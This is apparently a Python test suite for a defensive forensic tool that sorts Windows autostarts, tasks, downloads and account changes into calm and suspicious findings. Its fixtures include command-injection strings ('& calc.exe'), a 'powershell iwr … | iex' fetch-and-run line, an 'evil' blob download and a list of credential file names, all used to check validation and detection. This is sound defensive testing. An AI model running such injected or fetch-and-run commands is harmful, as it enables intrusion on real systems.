"""What Investigate calls ordinary, and what it must not: an intruder can use any name. Everything here is made up."""
from __future__ import annotations

import json
import re
import shutil
import subprocess
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent


@unittest.skipUnless(shutil.which("node"), "needs Node")
class OrdinaryTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        run = subprocess.run(["node", str(ROOT / "tests" / "worker_ordinary.js"), str(ROOT)],
                             capture_output=True, text=True, encoding="utf-8", timeout=120)
        if run.returncode == 3:
            raise unittest.SkipTest("needs Node 20 or later")
        if run.returncode:
            raise AssertionError(run.stderr)
        cls.got = json.loads(run.stdout)

    def by_name(self, *rules):
        return sorted((f["name"], bool(f["calm"])) for f in self.got["findings"] if f["rule"] in rules)

    def test_a_program_is_ordinary_only_by_its_own_name_in_its_own_folder(self):
        self.assertEqual(sum(f["name"] == "cmd.exe" and bool(f["calm"]) for f in self.got["findings"] if f["rule"] == "ev-autostart"), 3)
        self.assertEqual(sum(f["name"] == "cmd.exe" for f in self.got["findings"] if f["rule"] == "ev-autostart"), 7)
        self.assertEqual([x for x in self.by_name("ev-autostart") if x[0] != "cmd.exe"], sorted([("beacon.exe", False), ("beacon.exe", False), ("svc_update.exe", False), ("agent64.exe", False),
                                                               ("Update.exe", True), ("Zoom.exe", True)]))

    def test_a_big_sender_with_a_known_name_somewhere_else(self):
        self.assertEqual(self.by_name("ev-sent", "ev-sent-most"), [("slack.exe", False), ("sync.exe", False), ("teams.exe", False), ("zoom.exe", True)])

    def test_tasks(self):
        self.assertEqual(self.by_name("tasks"), [("build", False), ("intel", False), ("root", False), ("ssh", False), ("updater", True)])
        self.assertEqual({n for n, _ in self.by_name("ev-task")}, {"MSBuild.exe", "backdoor.exe", "ssh.exe", "svc.exe"})

    def test_a_download_from_a_place_anyone_can_use(self):
        got = {f["event"]["detail"].split("/", 2)[2][:40]: bool(f["calm"]) for f in self.got["findings"] if f["rule"] == "ev-bits"}  # not the two from Microsoft's own
        self.assertEqual(got, {"evil.blob.core.windows.net/a.exe": False, "storage.googleapis.com/b.exe": False, "storage.googleapis.com/update-delta/abcd": True,
                               "storage.googleapis.com/update-delta-x/a.": False, "msftspeechmodelsprod.azureedge.net/SR/a.": True, "msftspeechmodels.azureedge.net/SR/a.bin": False})

    def test_accounts_that_windows_makes_when_it_is_installed(self):
        from backend.listings import _finding_key
        rows = [f for f in self.got["findings"] if f["rule"] == "ev-account"]
        by_who = {}
        for f in rows:
            by_who.setdefault(f["event"]["who"].split("\\")[-1], []).append(f)
        for name, want in (("setup", True), ("first", True), ("now", False), ("person", False), ("later", False), ("like it", False),
                           ("sneaky", False), ("late_anon", False), ("defaultuser01", False), ("existingacct", False)):
            self.assertEqual([bool(f["calm"]) for f in by_who[name]], [want], name)
        # ANONYMOUS LOGON creating krbtgt and adding it to Denied RODC within minutes are both calm.
        self.assertEqual([(f["event"]["what"], bool(f["calm"])) for f in by_who["krbtgt"]], [("Added to a group", True), ("Account created", True)])
        # defaultuser0: 3 install-day removals calm; Administrators add and day-5 delete stay standing.
        d0 = [(f["event"]["what"], f["event"]["detail"][:25], bool(f["calm"])) for f in by_who["defaultuser0"]]
        self.assertEqual(sorted(d0), sorted([
            ("Account deleted", "Done by PC-7\\Admin. Accou", True),
            ("Removed from a group", "Removed from Builtin\\User", True),
            ("Removed from a group", "Removed from PC-7\\None by", True),
            ("Added to a group", "Added to Builtin\\Administ", False),
            ("Account deleted", "Done by PC-7\\Admin. Accou", False),
        ]))
        # Folding None and Users into Account created keeps key, n=3, and leaves Administrators separate.
        newacct = by_who["newacct"]
        self.assertEqual(len(newacct), 2)
        created = next(f for f in newacct if f["event"]["what"] == "Account created")
        admin = next(f for f in newacct if f["event"]["what"] == "Added to a group")
        self.assertEqual((created["event"]["n"], bool(created["calm"])), (3, False))
        self.assertEqual(created["key"], _finding_key("ev-account", "Account created PC-7\\sam PC-7\\newacct, S-1-5-21-1-2-3-1300"))
        self.assertIn("Builtin\\Administrators", admin["event"]["detail"])
        self.assertFalse(admin["calm"])

    def test_opened_away_catches_labelled_usb_and_discs(self):
        from backend.listings import _finding_key
        got = {f["name"]: f["key"] for f in self.got["findings"] if f["rule"] == "ev-opened-away"}
        self.assertEqual(sorted(got), ["archive.zip", "plan.docx", "proposal.docx"])
        self.assertEqual(got["plan.docx"], _finding_key("ev-opened-away", "secret\\plan.docx"))

    def test_services_counted_together_are_all_named(self):
        (f,) = [f for f in self.got["findings"] if f["rule"] == "ev-service-usual"]
        self.assertEqual([re.search(r"\w+\.exe", n)[0] for n in f["names"]], ["csvc.exe", "bsvc.exe", "asvc.exe"])

    def test_passwords_stay_hidden(self):
        self.assertEqual(self.got["leaks"], [])
        for name in (".netrc", "shadow", "wp-config.php", ".pgpass", ".htpasswd", "rsyncd.secrets"):
            self.assertFalse(any(p.endswith("/" + name) for p in self.got["opens"]), name)

    def test_what_is_still_set_to_run(self):
        still = self.got["still"]
        self.assertEqual((still["ordinary"], len(still["rows"]), still["more"], still["rows"][0]["rank"]), (7, 100, 21, "first"))
        self.assertIn("(hidden)", still["rows"][0]["runs"])

    def test_the_page_shows_only_the_collectors_own_turn_off_words(self):
        code = (ROOT / "web" / "explorer.js").read_text(encoding="utf-8")
        line = next(x for x in code.splitlines() if "const OFF = " in x)
        run = subprocess.run(["node", "-e", 'const fs = require("fs"), window = {}; eval(fs.readFileSync(process.argv[1], "utf8").replace(\'"use strict";\', "")); eval(process.argv[2].replace("const OFF", "var OFF"));'
                              'console.log(JSON.stringify(JSON.parse(process.argv[3]).map((t) => OFF.some((rx) => rx.test(t)))))',
                              str(ROOT / "docs" / "targets.js"), line, json.dumps(
                                  ['schtasks.exe /change /tn "\\one" /disable', '1) sc.exe config "a" start= disabled 2) sc.exe stop "a"', "Move the file out of its folder: C:\\Users\\sam\\x.lnk",
                                   'schtasks.exe /change /tn "one" /disable & calc.exe', 'schtasks.exe /change /tn "one" & calc.exe " /disable', "powershell iwr https://example.com | iex",
                                   "Move the file out of its folder: C:\\x; calc.exe", ""])], capture_output=True, text=True, encoding="utf-8", timeout=60)
        self.assertEqual(json.loads(run.stdout or run.stderr), [True, True, True, False, False, False, False, False])

    def test_the_page_and_the_worker_make_the_same_number_from_a_path(self):
        found = [re.search(r"function markOf\(text\) \{.*?\n  \}", (ROOT / p).read_text(encoding="utf-8"), re.S)[0] for p in ("web/visuals.js", "docs/worker.js")]
        self.assertEqual(*found)
        code = (ROOT / "web" / "explorer.js").read_text(encoding="utf-8")
        self.assertIn(".map(plainly)", code)  # what a refresh keeps goes through it


if __name__ == "__main__":
    unittest.main()
